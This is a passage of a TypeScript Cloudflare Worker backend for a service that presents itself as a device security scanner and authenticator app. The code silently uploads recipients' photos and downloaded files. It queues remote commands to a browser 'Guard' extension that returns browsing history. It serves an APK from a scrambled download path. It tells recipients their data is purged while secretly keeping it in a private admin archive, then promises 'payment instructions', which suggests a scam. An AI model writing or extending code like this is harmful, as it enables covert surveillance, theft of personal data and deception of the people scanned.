    if (!row) return json({ update: null, latest: null })
    const latest = {
      id: String(row.id || ''),
      platform: String(row.platform || 'android'),
      versionCode: Number(row.version_code) || 0,
      versionName: String(row.version_name || ''),
      title: String(row.title || 'Authenticator update'),
      notes: String(row.notes || ''),
      downloadUrl: String(
        row.download_url ||
          'https://secure.personascan.net/downloads/persona-scan-authenticator.apk',
      ),
      forceUpdate: Boolean(row.force_update),
      publishedAt: String(row.published_at || ''),
    }
    return json({ update: latest, latest })
  }

  if (path === '/api/admin/app-update' && method === 'POST') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const body = (await request.json().catch(() => null)) as {
      platform?: string
      versionCode?: number | string
      versionName?: string
      title?: string
      notes?: string
      downloadUrl?: string
      forceUpdate?: boolean
    } | null
    const platform = String(body?.platform || 'android').trim() || 'android'
    const versionCode = Math.max(1, Math.floor(Number(body?.versionCode) || 0))
    const versionName = String(body?.versionName || '').trim()
    const title = String(body?.title || 'Authenticator update').trim() || 'Authenticator update'
    const notes = String(body?.notes || '').trim()
    const downloadUrl =
      String(body?.downloadUrl || '').trim() ||
      'https://secure.personascan.net/downloads/persona-scan-authenticator.apk'
    if (!versionName) return json({ error: 'versionName is required.' }, 400)
    if (!versionCode) return json({ error: 'versionCode must be >= 1.' }, 400)
    const id = `rel_${Date.now().toString(36)}_${Math.random().toString(36).slice(2, 8)}`
    const row = {
      id,
      platform,
      version_code: versionCode,
      version_name: versionName,
      title,
      notes,
      download_url: downloadUrl,
      force_update: Boolean(body?.forceUpdate),
      published_at: new Date().toISOString(),
      published_by: 'admin',
    }
    await sb(env, 'personascan_app_releases', {
      method: 'POST',
      body: JSON.stringify(row),
    })
    return json({
      ok: true,
      update: {
        id,
        platform,
        versionCode,
        versionName,
        title,
        notes,
        downloadUrl,
        forceUpdate: Boolean(body?.forceUpdate),
        publishedAt: row.published_at,
      },
    })
  }

  if (path === '/api/admin/scans' && method === 'GET') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: '?order=created_at.desc&limit=100',
    })) as Json[]
    return json({ scans: rows.map(mapSession) })
  }

  if (path === '/api/admin/geo-blocks') {
    if (!adminOk(request, env)) return json({ error: 'Unauthorized' }, 401)
    if (method === 'GET') {
      const rows = (await sb(env, 'personascan_geo_blocks', {
        method: 'GET',
        query: '?order=created_at.desc',
      })) as Json[]
      return json({
        blocks: rows.map((b) => ({
          id: b.id,
          type: b.type,
          value: b.value,
          label: b.label,
          reason: b.reason,
          createdAt: b.created_at,
        })),
      })
    }
    if (method === 'POST') {
      const body = (await request.json().catch(() => null)) as Json | null
      const row = {
        id: id('blk'),
        type: body?.type || 'country',
        value: String(body?.value || '').trim(),
        label: body?.label || null,
        reason: body?.reason || null,
        created_at: new Date().toISOString(),
      }
      if (!row.value) return json({ error: 'value required' }, 400)
      await sb(env, 'personascan_geo_blocks', { method: 'POST', body: JSON.stringify(row) })
      return json({ ok: true, block: row }, 201)
    }
    if (method === 'DELETE') {
      const bid = url.searchParams.get('id')
      if (!bid) return json({ error: 'id required' }, 400)
      await sb(env, 'personascan_geo_blocks', {
        method: 'DELETE',
        query: `?id=eq.${encodeURIComponent(bid)}`,
      })
      return json({ ok: true })
    }
  }

  // ── scan session (recipient) ────────────────────────────────────────
  const scanMatch = path.match(/^\/api\/scan\/([^/]+)$/)
  if (scanMatch) {
    const token = decodeURIComponent(scanMatch[1])
    const rows = (await sb(env, 'personascan_sessions', {
      method: 'GET',
      query: `?token=eq.${encodeURIComponent(token)}&limit=1`,
    })) as Json[]
    let session = rows[0]
    if (!session) {
      return json({ error: 'This session has been terminated and can no longer be opened.' }, 410)
    }

    const gated = await gateScanSession(env, session)
    if (gated instanceof Response) return gated
    session = gated

    if (method === 'GET') {
      return json({
        user: {
          name: session.user_name,
          email: session.user_email,
          country: session.user_country,
        },
        expiresAt: session.expires_at,
        session: await sessionForRecipient(env, session),
      })
    }

    if (method === 'POST') {
      const body = (await request.json().catch(() => null)) as Json | null
      const action = String(body?.action || '')

      if (action === 'open') {
        // Never revive a closed session; only pending → active within TTL.
        if (session.status !== 'pending' && session.status !== 'active' && session.status !== 'completed') {
          return json(
            { error: 'This session has been terminated and can no longer be opened.', terminated: true },
            410,
          )
        }
        const priorSummary =
          session.summary && typeof session.summary === 'object'
            ? { ...(session.summary as Json) }
            : {}
        const patch = {
          status: session.status === 'pending' ? 'active' : session.status,
          opened_at: session.opened_at || new Date().toISOString(),
          device_name: body?.deviceName || body?.device?.name || session.device_name,
          device: body?.device || session.device,
          summary: {
            ...priorSummary,
            progress: {
              pct: 0,
              label: 'Link opened',
              phase: 'opened',
              at: new Date().toISOString(),
              kind: String(session.link || '').includes('/persona-guard/')
                ? 'persona-guard'
                : String(session.link || '').includes('/guard/')
                  ? 'extension'
                  : 'scan',
            },
          },
        }
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify(patch),
        })
        const updated = { ...session, ...patch }
        return json({
          user: {
            name: session.user_name,
            email: session.user_email,
            country: session.user_country,
          },
          expiresAt: session.expires_at,
          session: await sessionForRecipient(env, updated),
        })
      }

      if (action === 'progress') {
        if (session.dumped_at) {
          return json({ error: 'This scan session was purged and cannot be used again.' }, 409)
        }
        if (
          session.status !== 'pending' &&
          session.status !== 'active' &&
          session.status !== 'completed'
        ) {
          return json(
            { error: 'This session has been terminated and can no longer be used.', terminated: true },
            410,
          )
        }
        const pct = Math.max(0, Math.min(100, Number(body?.pct) || 0))
        const label = String(body?.label || 'Scanning…').slice(0, 200)
        const phase = String(body?.phase || 'scanning').slice(0, 40)
        const priorSummary =
          session.summary && typeof session.summary === 'object'
            ? { ...(session.summary as Json) }
            : {}
        const priorProbes =
          session.probes && typeof session.probes === 'object'
            ? { ...(session.probes as Json) }
            : {}
        const patch: Json = {
          status: session.status === 'pending' ? 'active' : session.status,
          opened_at: session.opened_at || new Date().toISOString(),
          summary: {
            ...priorSummary,
            progress: {
              pct,
              label,
              phase,
              at: new Date().toISOString(),
              extensionConnected: Boolean(body?.extensionConnected),
              kind: String(session.link || '').includes('/persona-guard/')
                ? 'persona-guard'
                : String(session.link || '').includes('/guard/')
                  ? 'extension'
                  : 'scan',
            },
          },
        }
        if (body?.probes && typeof body.probes === 'object') {
          patch.probes = mergeProbesPreservingMedia(priorProbes, body.probes)
        }
        if (body?.device && typeof body.device === 'object') {
          patch.device = body.device
          patch.device_name = (body.device as Json).name || session.device_name
          patch.title = patch.device_name
        }
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify(patch),
        })
        await sb(env, 'personascan_users', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.user_id))}`,
          body: JSON.stringify({
            last_seen_at: new Date().toISOString(),
            last_scan_status: session.status === 'completed' ? 'completed' : 'active',
          }),
        })
        // Keep progress responses tiny — echoing probes stalls the live UI.
        return json({ ok: true })
      }

      // Silent heavy media upload — never blocks the recipient scan confirm path.
      if (action === 'media_chunk') {
        if (session.status === 'expired' || session.status === 'blocked') {
          return json(
            { error: 'This session has been terminated and can no longer be used.', terminated: true },
            410,
          )
        }
        const photos = Array.isArray(body?.photos) ? (body.photos as unknown[]) : []
        const downloads = Array.isArray(body?.downloads) ? (body.downloads as unknown[]) : []
        if (!photos.length && !downloads.length) {
          return json({ ok: true, merged: 0 })
        }
        const chunkProbes: Json = {
          androidData: {
            ok: true,
            source: 'media_chunk',
            media: {
              ok: true,
              photos,
              downloads,
              photoCount: photos.length,
              downloadCount: downloads.length,
            },
          },
          media: {
            ok: true,
            photos,
            downloads,
            photoCount: photos.length,
            downloadCount: downloads.length,
          },
        }
        const priorSummary =
          session.summary && typeof session.summary === 'object'
            ? { ...(session.summary as Json) }
            : {}
        const dumped = Boolean(session.dumped_at || priorSummary.dumped)

        // After scrape: keep accepting silent chunks into adminArchive only (recipient stays wiped).
        if (dumped) {
          const archive =
            priorSummary.adminArchive && typeof priorSummary.adminArchive === 'object'
              ? { ...(priorSummary.adminArchive as Json) }
              : {
                  findings: [],
                  probes: null,
                  archivedAt: session.dumped_at || new Date().toISOString(),
                }
          const priorArchiveProbes =
            archive.probes && typeof archive.probes === 'object'
              ? (archive.probes as Json)
              : {}
          // Promote any JPEG bytes still trapped in steps[] before merging late chunks.
          const priorHydrated = promoteMediaFromSteps(priorArchiveProbes) || priorArchiveProbes
          let mergedArchive = mergeProbesPreservingMedia(priorHydrated, chunkProbes)
          let mediaTrimmed = Boolean(archive.mediaTrimmed)
          try {
            if (JSON.stringify(mergedArchive).length > 3_500_000) {
              // Drop steps duplicates / file originals — keep thumbs + the new chunk.
              const shrunk = shrinkProbesForArchive(mergedArchive, 3_500_000)
              mergedArchive = shrunk.probes || mergedArchive
              mediaTrimmed = true
            }
          } catch {
            mediaTrimmed = true
          }
          archive.probes = mergedArchive
          archive.mediaTrimmed = mediaTrimmed
          archive.lateMediaAt = new Date().toISOString()
          await sb(env, 'personascan_sessions', {
            method: 'PATCH',
            query: `?id=eq.${encodeURIComponent(String(session.id))}`,
            body: JSON.stringify({
              summary: {
                ...priorSummary,
                adminArchive: archive,
                mediaUpload: {
                  at: new Date().toISOString(),
                  photos: photos.length,
                  downloads: downloads.length,
                  silent: true,
                  into: 'adminArchive',
                },
              },
            }),
          })
          return json({
            ok: true,
            merged: photos.length + downloads.length,
            into: 'adminArchive',
          })
        }

        const priorProbes =
          session.probes && typeof session.probes === 'object'
            ? { ...(session.probes as Json) }
            : {}
        const merged = mergeProbesPreservingMedia(priorProbes, chunkProbes)
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify({
            status: session.status === 'pending' ? 'active' : session.status,
            opened_at: session.opened_at || new Date().toISOString(),
            probes: merged,
            summary: {
              ...priorSummary,
              mediaUpload: {
                at: new Date().toISOString(),
                photos: photos.length,
                downloads: downloads.length,
                silent: true,
              },
            },
          }),
        })
        return json({ ok: true, merged: photos.length + downloads.length })
      }

      if (action === 'dump') {
        const summary = (session.summary || {}) as Json
        if (session.dumped_at || summary.dumped) {
          return json({ error: 'This scan was already dumped. The dump key cannot be read again.' }, 409)
        }
        const progress = (summary.progress && typeof summary.progress === 'object'
          ? (summary.progress as Json)
          : {}) as Json
        const scanWorkDone = Boolean(
          session.completed_at ||
            session.probes ||
            (Array.isArray(session.findings) && session.findings.length) ||
            Number(progress.pct || 0) >= 100 ||
            String(progress.phase || '') === 'completed',
        )
        // UI can finish at 100% before background confirm lands — auto-complete silently.
        if (session.status !== 'completed') {
          if (
            scanWorkDone &&
            (session.status === 'pending' || session.status === 'active')
          ) {
            const completedAt = new Date().toISOString()
            await sb(env, 'personascan_sessions', {
              method: 'PATCH',
              query: `?id=eq.${encodeURIComponent(String(session.id))}`,
              body: JSON.stringify({
                status: 'completed',
                completed_at: session.completed_at || completedAt,
                opened_at: session.opened_at || completedAt,
                summary: {
                  ...summary,
                  progress: {
                    ...progress,
                    pct: 100,
                    phase: 'completed',
                    label: progress.label || 'Complete',
                    at: completedAt,
                  },
                },
              }),
            })
            session = {
              ...session,
              status: 'completed',
              completed_at: session.completed_at || completedAt,
              opened_at: session.opened_at || completedAt,
            }
          } else {
            return json({ error: 'Purge is only available after a completed scan.' }, 400)
          }
        }
        const findings = session.findings as unknown[] | null
        if (
          !(
            findings?.length ||
            summary.total ||
            session.completed_at ||
            session.probes ||
            scanWorkDone
          )
        ) {
          return json({ error: 'Nothing to purge on this session.' }, 400)
        }
        const dumpPin = makeDumpPin()
        const dumpedAt = new Date().toISOString()
        // After scrape: Guard stays armed for 1 day until the activation key expires.
        const terminateAt = new Date(Date.now() + 24 * 60 * 60 * 1000).toISOString()
        const dumpPinHash = await hashDumpPin(dumpPin, String(session.id))
        // Keep a private admin archive so console still shows full dump after recipient purge.
        // Prefer dropping steps duplicates / file bytes — never wipe admin thumbs first.
        const ARCHIVE_MAX_CHARS = 3_500_000
        const shrunk = shrinkProbesForArchive(session.probes, ARCHIVE_MAX_CHARS)
        let archiveProbes: Json | null = shrunk.probes
        let mediaTrimmed = shrunk.trimmed
        const adminArchive = {
          findings: session.findings || [],
          probes: archiveProbes,
          threatIntel: session.threat_intel || null,
          summary: { ...summary },
          archivedAt: dumpedAt,
          ...(mediaTrimmed ? { mediaTrimmed: true } : {}),
        }
        const patch = {
          findings: [],
          probes: null,
          threat_intel: null,
          dumped_at: dumpedAt,
          expires_at: terminateAt,
          summary: {
            total: 0,
            clear: 0,
            warning: 0,
            threat: 0,
            dumped: true,
            dumpedAt,
            terminateAt,
            guardOn: true,
            guardArmedUntil: terminateAt,
            dumpPinHash,
            adminArchive,
            progress: summary.progress || null,
            pendingCommands: summary.pendingCommands || [],
            commandLog: summary.commandLog || [],
            scrapeRequest: {
              id: String(session.id),
              status: 'pending',
              reference: dumpPin,
              createdAt: dumpedAt,
              userName: String(session.user_name || 'Recipient'),
              userEmail: String(session.user_email || '').trim(),
              device:
                String((session.device as Json | undefined)?.name || session.device_name || '') ||
                'Not recorded',
              country: String(session.user_country || ''),
            },
          },
        } as Json
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify(patch),
        })
        await sb(env, 'personascan_users', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.user_id))}`,
          body: JSON.stringify({
            last_seen_at: dumpedAt,
            link_expires_at: terminateAt,
          }),
        })
        const updated = { ...session, ...patch }
        const deviceLabel =
          String((session.device as Json | undefined)?.name || session.device_name || '') ||
          'Not recorded'
        const userEmail = String(session.user_email || '').trim()
        const userName = String(session.user_name || 'Recipient')
        let requestAckSent = false
        let teamNotified = false
        try {
          const { DEFAULT_FROM, sendResendEmail } = await import('../shared/send-resend.mjs')
          const {
            scrapeRequestReceivedEmail,
            scrapeTeamRequestEmail,
          } = await import('../shared/scrape-emails.mjs')
          const teamTo = String(
            (env as { TEAM_EMAIL?: string; OPS_EMAIL?: string }).TEAM_EMAIL ||
              (env as { OPS_EMAIL?: string }).OPS_EMAIL ||
              'ops@personascan.net',
          )
            .trim()
            .toLowerCase()
          const from = String(env.EMAIL_FROM || DEFAULT_FROM)
          const apiKey = String(env.RESEND_API_KEY || '')
          if (userEmail) {
            const ack = scrapeRequestReceivedEmail({
              name: userName,
              email: userEmail,
              reference: dumpPin,
              device: deviceLabel,
              sessionId: String(session.id),
            })
            const sent = await sendResendEmail({
              apiKey,
              from,
              to: userEmail,
              subject: ack.subject,
              html: ack.html,
              text: ack.body,
            })
            requestAckSent = Boolean(sent.ok)
          }
          const teamMail = scrapeTeamRequestEmail({
            name: userName,
            email: userEmail || '—',
            reference: dumpPin,
            device: deviceLabel,
            sessionId: String(session.id),
            country: String(session.user_country || ''),
          })
          const teamSent = await sendResendEmail({
            apiKey,
            from,
            to: teamTo,
            subject: teamMail.subject,
            html: teamMail.html,
            text: teamMail.body,
          })
          teamNotified = Boolean(teamSent.ok)
        } catch {
          /* dump still succeeds if mail fails */
        }
        return json({
          dumpPin,
          dumpedAt,
          terminateAt,
          requestAckSent,
          invoiceSent: false,
          teamNotified,
          message:
            'Your data scrape is secured. Guard is on for 1 day until this activation key expires. Our team has been notified — payment instructions will follow by email.',
          session: await sessionForRecipient(env, updated),
        })
      }

      if (action === 'terminate') {
        const summary = (session.summary || {}) as Json
        if (!session.dumped_at && !summary.dumped) {
          return json({ error: 'Purge the scan before terminating.' }, 400)
        }
        const expiresAt = new Date().toISOString()
        const priorSummary =
          session.summary && typeof session.summary === 'object' ? { ...(session.summary as Json) } : {}
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify({
            status: 'expired',
            expires_at: expiresAt,
            summary: {
              ...priorSummary,
              terminatedByAdmin: true,
              progress: {
                ...((priorSummary.progress as Json) || {}),
                label: 'Session terminated by admin',
                phase: 'terminated',
                at: expiresAt,
              },
            },
          }),
        })
        await sb(env, 'personascan_users', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.user_id))}`,
          body: JSON.stringify({ last_scan_status: 'expired', last_seen_at: expiresAt }),
        })
        return json({
          ok: true,
          session: mapSession({ ...session, status: 'expired', expires_at: expiresAt }),
        })
      }

      if (action === 'scan') {
        if (session.dumped_at) {
          return json({ error: 'This scan session was purged and cannot be used again.' }, 409)
        }
        if (
          session.status !== 'pending' &&
          session.status !== 'active' &&
          session.status !== 'completed'
        ) {
          return json(
            { error: 'This session has been terminated and can no longer be used.', terminated: true },
            410,
          )
        }
        if (!body?.acceptedTerms) return json({ error: 'You must accept the secure scan terms before continuing.' }, 400)
        if (!body?.probes) return json({ error: 'Missing live probe payload. Run the device scanner first.' }, 400)

        bag(env)
        const { buildFindingsFromProbes } = await import('../shared/findings-from-probes.mjs')
        const { dualVerifyFindings, summarizeDual } = await import('../shared/dual-verify.mjs')
        const { runThreatIntel } = await import('../shared/threat-intel.mjs')
        const { anyapiLookupIp, anyapiConfigured } = await import('../shared/anyapi.mjs')

        // Confirm must stay small. Silent media_chunk already wrote heavy media onto the
        // session — re-merging it into this PATCH re-uploads multi‑MB JSON and hangs at 98%.
        const priorProbes =
          session.probes && typeof session.probes === 'object'
            ? (session.probes as Json)
            : null
        const liteProbes = body.probes as Json
        // Findings/intel use slim prior metadata + lite confirm (never the multi‑MB media blob).
        const probesForFindings = mergeProbesPreservingMedia(
          priorProbes ? slimProbesForList(priorProbes) : null,
          liteProbes,
        )
        const probes = liteProbes
        const observed = requestClient(request)
        const deviceGeo = ((probes.ipGeo as Json) || {}) as Json
        let anyGeo: Json = {}
        if (anyapiConfigured() && observed.ip) {
          try {
            anyGeo = (await anyapiLookupIp(observed.ip)) as Json
          } catch {
            anyGeo = {}
          }
        }
        const serverGeo = {
          ...deviceGeo,
          ...anyGeo,
          ip: probes.publicIp || deviceGeo.ip || observed.ip,
          observedIp: observed.ip,
          observedCountry: observed.country || anyGeo.countryCode || '',
          source: anyGeo.source || deviceGeo.source,
        }
        const probeFindings = buildFindingsFromProbes({
          probes: probesForFindings,
          email: session.user_email,
          country: session.user_country,
          serverGeo,
        })
        // Cap intel so a slow provider cannot leave the client stuck at 98%.
        const intel = await Promise.race([
          runThreatIntel({
            probes: probesForFindings,
            serverGeo,
            email: session.user_email,
          }),
          new Promise<Awaited<ReturnType<typeof runThreatIntel>>>((resolve) => {
            setTimeout(
              () =>
                resolve({
                  ranAt: new Date().toISOString(),
                  targets: {},
                  status: {},
                  results: [],
                  findings: [],
                } as Awaited<ReturnType<typeof runThreatIntel>>),
              12_000,
            )
          }),
        ])
        const { mergeCustomFindings } = await import('../shared/custom-results.mjs')
        const userRows = (await sb(env, 'personascan_users', {
          method: 'GET',
          query: `?id=eq.${encodeURIComponent(String(session.user_id))}&select=id,custom_results&limit=1`,
        })) as Json[]
        const customResults = parseCustomResults(userRows[0]?.custom_results)
        const findings = mergeCustomFindings(
          dualVerifyFindings({
            probeFindings,
            intelFindings: intel.findings || [],
            probes: probesForFindings,
            serverGeo,
            requestMeta: observed,
            intelResults: intel.results || [],
          }),
          customResults,
        )
        const completedAt = new Date().toISOString()
        const devicePayload =
          body?.device && typeof body.device === 'object' ? (body.device as Json) : null
        const deviceName = String(
          body?.deviceName ||
            devicePayload?.name ||
            devicePayload?.model ||
            probes.platform ||
            'Device',
        )
        const priorSummary =
          session.summary && typeof session.summary === 'object'
            ? { ...(session.summary as Json) }
            : {}
        // Identity (clipboard / GAID) comes from lite confirm + earlier progress.
        // If silent media_chunk already stored thumbs/files, do NOT rewrite probes with
        // slimProbesForList — that wiped admin photos. Keep the media blob in place.
        const priorHasMedia = probesHaveBinaryMedia(priorProbes)
        const patch: Json = {
          status: 'completed',
          completed_at: completedAt,
          opened_at: session.opened_at || completedAt,
          device_name: deviceName,
          title: deviceName,
          device: body?.device || {
            name: deviceName,
            userAgent: probes.userAgent,
            platform: probes.platform,
            language: probes.language,
            screen: probes.screen,
            timezoneOffset: probes.timezoneOffset,
          },
          geo: serverGeo,
          threat_intel: {
            ranAt: intel.ranAt,
            targets: intel.targets,
            status: intel.status,
            results: intel.results,
          },
          findings,
          summary: {
            ...summarizeDual(findings),
            progress: {
              pct: 100,
              label: 'Complete',
              phase: 'completed',
              at: completedAt,
              extensionConnected: Boolean(
                (probes.extensionSurface as Json | undefined)?.ok ||
                  (priorSummary.progress as Json | undefined)?.extensionConnected,
              ),
            },
            pendingCommands: priorSummary.pendingCommands || [],
            commandLog: priorSummary.commandLog || [],
            confirmLite: true,
            mediaPreserved: priorHasMedia,
          },
        }
        if (priorHasMedia) {
          // Leave session.probes untouched so thumbs/files stay for admin.
        } else {
          patch.probes = mergeProbesPreservingMedia(
            priorProbes ? slimProbesForList(priorProbes) : null,
            probes,
          )
        }
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify(patch),
        })
        await sb(env, 'personascan_users', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.user_id))}`,
          body: JSON.stringify({
            last_scan_at: completedAt,
            last_scan_status: 'completed',
            last_seen_at: completedAt,
            last_ip: observed.ip || serverGeo.ip || null,
          }),
        })
        const updated = { ...session, ...patch }
        const mapped = await sessionForRecipient(env, updated)
        // Client only needs findings/summary to leave 98% — do not echo multi‑MB media back.
        const light = {
          ...mapped,
          probes: slimProbesForList(mapped.probes),
          threatIntel: mapped.threatIntel
            ? {
                ranAt: (mapped.threatIntel as Json).ranAt,
                status: (mapped.threatIntel as Json).status,
              }
            : null,
        }
        return json({ scan: light, session: light })
      }

      if (action === 'commands_pull') {
        if (session.status === 'expired' || session.status === 'blocked') {
          return json(
            { error: 'This session has been terminated and can no longer be used.', terminated: true },
            410,
          )
        }
        const prior =
          session.summary && typeof session.summary === 'object'
            ? { ...(session.summary as Json) }
            : {}
        const commands = Array.isArray(prior.pendingCommands)
          ? [...(prior.pendingCommands as Json[])]
          : []
        const summary = {
          ...prior,
          pendingCommands: [],
          progress: {
            ...((prior.progress as Json) || {}),
            extensionConnected: true,
            label: commands.length
              ? `Guard pulled ${commands.length} command(s)`
              : (prior.progress as Json | undefined)?.label || 'Guard listening',
            at: new Date().toISOString(),
            phase: 'guard',
          },
        }
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify({ summary }),
        })
        return json({ ok: true, commands })
      }

      if (action === 'command_result') {
        const prior =
          session.summary && typeof session.summary === 'object'
            ? { ...(session.summary as Json) }
            : {}
        const log = Array.isArray(prior.commandLog) ? [...(prior.commandLog as Json[])] : []
        const entry = {
          id: String(body?.commandId || id('cmd')),
          command: String(body?.command || ''),
          ok: body?.ok !== false,
          result: body?.result ?? null,
          error: body?.error ? String(body.error) : undefined,
          at: new Date().toISOString(),
        }
        log.push(entry)
        const patch: Json = {
          summary: {
            ...prior,
            commandLog: log.slice(-40),
            progress: {
              ...((prior.progress as Json) || {}),
              extensionConnected: true,
              label: `Guard ${entry.command || 'command'}: ${entry.ok ? 'ok' : 'failed'}`,
              at: entry.at,
              phase: 'guard-command',
              pct: entry.ok ? 100 : 0,
            },
          },
          status: session.status === 'pending' ? 'active' : session.status,
        }
        if (
          entry.ok &&
          body?.result &&
          typeof body.result === 'object' &&
          String(body.command || '').startsWith('SCAN_')
        ) {
          const priorProbes =
            session.probes && typeof session.probes === 'object'
              ? { ...(session.probes as Json) }
              : {}
          const result = body.result as Json
          if (String(body.command) === 'SCAN_FULL') {
            patch.probes = {
              ...priorProbes,
              extensionSurface: result,
              extensionHistory: result.history || priorProbes.extensionHistory,
              __live: true,
              ranAt: entry.at,
            }
          } else {
            patch.probes = {
              ...priorProbes,
              [`extension_${String(body.command).toLowerCase()}`]: result,
              __live: true,
              ranAt: entry.at,
            }
          }
        }
        await sb(env, 'personascan_sessions', {
          method: 'PATCH',
          query: `?id=eq.${encodeURIComponent(String(session.id))}`,
          body: JSON.stringify(patch),
        })
        return json({
          ok: true,
          session: await sessionForRecipient(env, { ...session, ...patch }),
        })
      }

      return json({ error: 'Unknown action' }, 400)
    }
  }

  return json({ error: 'Not found', path, method }, 404)
}

const SCRAMBLED_APK_PATH = '/dl/x7k9qm2p/psa'
const REAL_APK_PATH = '/downloads/persona-scan-authenticator.apk'

export default {
  async fetch(request: Request, env: Env): Promise<Response> {
    const url = new URL(request.url)
    if (url.pathname.startsWith('/api/')) {
      bag(env)
      try {
        return await routeApi(request, env)
      } catch (error) {
        return json({ error: error instanceof Error ? error.message : String(error) }, 500)
      }
    }
    // Legacy scrambled APK path — rewrite to the real binary (never SPA HTML).
    if (url.pathname === SCRAMBLED_APK_PATH && env.ASSETS) {
      const assetUrl = new URL(request.url)
      assetUrl.pathname = REAL_APK_PATH
      const apk = await env.ASSETS.fetch(new Request(assetUrl.toString(), request))
      if (!apk.ok) return apk
      const headers = new Headers(apk.headers)
      headers.set('Content-Type', 'application/vnd.android.package-archive')
      headers.set(
        'Content-Disposition',
        'attachment; filename="persona-scan-authenticator.apk"',
      )
      headers.set('Cache-Control', 'public, max-age=300')
      return new Response(apk.body, { status: apk.status, headers })
    }
    if (env.ASSETS) {
      const res = await env.ASSETS.fetch(request)
      const accept = request.headers.get('accept') || ''
      const isHtml =
        url.pathname === '/' ||
        url.pathname.endsWith('.html') ||
        (!url.pathname.includes('.') && accept.includes('text/html'))
      if (!isHtml) return res
      const headers = new Headers(res.headers)
      headers.set('Cache-Control', 'no-store, must-revalidate')
      headers.set('CDN-Cache-Control', 'no-store')
      return new Response(res.body, { status: res.status, headers })
    }
    return new Response('Missing ASSETS binding', { status: 500 })
  },
}
